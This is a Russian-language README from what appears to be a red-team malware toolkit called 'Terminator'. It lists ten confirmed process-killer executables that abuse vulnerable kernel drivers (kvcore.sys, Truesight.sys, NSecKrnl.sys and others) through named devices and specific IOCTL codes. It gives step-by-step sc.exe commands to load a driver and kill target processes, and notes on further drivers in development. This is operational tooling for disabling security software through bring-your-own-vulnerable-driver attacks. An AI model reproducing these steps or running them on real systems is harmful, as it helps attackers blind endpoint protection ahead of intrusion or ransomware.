# Working — 100% подтверждённые киллеры

Сборки, на которых **реально убита жертва** (victim.exe, запущенная на этой машине)
через IOCTL собственного драйвера. Каждый PASS воспроизводим в тестах
`..\tests\test.ps1` (2+ прогона: harness_run3 / harness_run4, 12.12.2026).

| Киллер | Драйвер | Устройство / механизм | Результат |
|---|---|---|---|
| `terminator_kvcore.exe` | `kvcore.sys` | minifilter, comm port `\KvCorePortX0` | PASS ×3 |
| `terminator_Alinubx.exe` | `Alinubx.sys` | `\\.\Alinubx` | PASS ×2 |
| `terminator_DCRCVDrv.exe` | `DCRCVDrv.sys` | `\\.\DCRCVDRV_U` | PASS ×2 |
| `terminator_eb.exe` | `eb.sys` | `\\.\eb` | PASS ×2 |
| `terminator_GoFly64.exe` | `GoFly64.sys` | `\\.\GoFly` | PASS ×2 |
| `terminator_PoisonX.exe` | `PoisonX.sys` | `\\.\{F8284233-48F4-4680-ADDD-F8284233}` | PASS ×2 |
| `terminator_wsftprm.exe` | `wsftprm.sys` | `\\.\Warsaw_PM` | PASS (run4) |
| `terminator_NSecKrnl.exe` | `NSecKrnl.sys` | `\\.\NSecKrnl`, IOCTL `0x2248E0` (QWORD PID; драйвер всегда возвращает `STATUS_UNSUCCESSFUL` → Error 31 в логе — это норма, килл выполняется) | PASS (run5, 12.12.2026) |
| `terminator_ZYArKit.exe` | `ZYArKit.sys` | `\\.\ZyArk`, IOCTL `0x22CEF0` (буфер 2108 B, PID внутри) | PASS (run6, 12.12.2026) |
| `terminator_Truesight.exe` | `Truesight.sys` | `\\.\TrueSight`, IOCTL `0x22E044` (DWORD PID; RE: третья cmp-ветка диспетчера `mov eax,0x22e044; je` → open→`ZwTerminateProcess`→close, примитивы runtime-resolved) | PASS (run7, 12.12.2026) |

Всё работает по одной схеме: драйвер грузится как сервис → `CreateFileW(device)` →
`DeviceIoControl(IOCTL_KILL, PID)`.

## Быстрый запуск (административный терминал)

```bat
cd /d D:\ "D:\Offensive  tool'kit\RED TEAM TOOLS\Malware\Terminator\working"

:: 1) жертва
start victim.exe

:: 2) драйвер (пример: kvcore)
sc.exe create kvcore type= kernel start= demand binPath= "D:\Offensive  tool'kit\RED TEAM TOOLS\Malware\Terminator\working\kvcore.sys"
sc.exe start kvcore

:: 3) киллер — убьёт все процессы с именем victim.exe
terminator_kvcore.exe -proc victim.exe
```

Прочие сервисные имена: `Alinubx`, `DCRCVDrv`, `eb`, `GoFly64`, `PoisonX`, `wsftprm`, `NSecKrnl`, `ZyArk`, `Truesight`
(имя сервиса = имя варианта).

После теста: `sc.exe stop <svc> && sc.exe delete <svc>`.

## Вспомогательное

- `victim.exe` — собственная жертва (бесконечный Sleep, без окон; notepad на этой
  машине — шим с handoff'ом, поэтому не используется).
- `devprobe.exe` — диагностика: `devprobe.exe -check <имя>` пробует открыть
  `\\.<имя>`, `devprobe.exe -probe <drv.sys> <svc>` находит, какое устройство
  создаёт драйвер (diff CreateFileW до/после загрузки).

## Не вошедшие (и почему)

- Остальные 40+ вариантов: либо device создаётся с задержкой/динамически
  (в работе: ретрай в киллерах + до-ревёрс), либо BSOD-риск
  (GGProtect64, viragt64, dkrtk, ktapi, throttlestop, BurntCigar, abyssworker —
  грузить только в VM / с флешбэком), либо нужен trusted-caller (SysDiag,
  AToolsKrnl64, mbamchameleon, DsArk64, 360Box64).
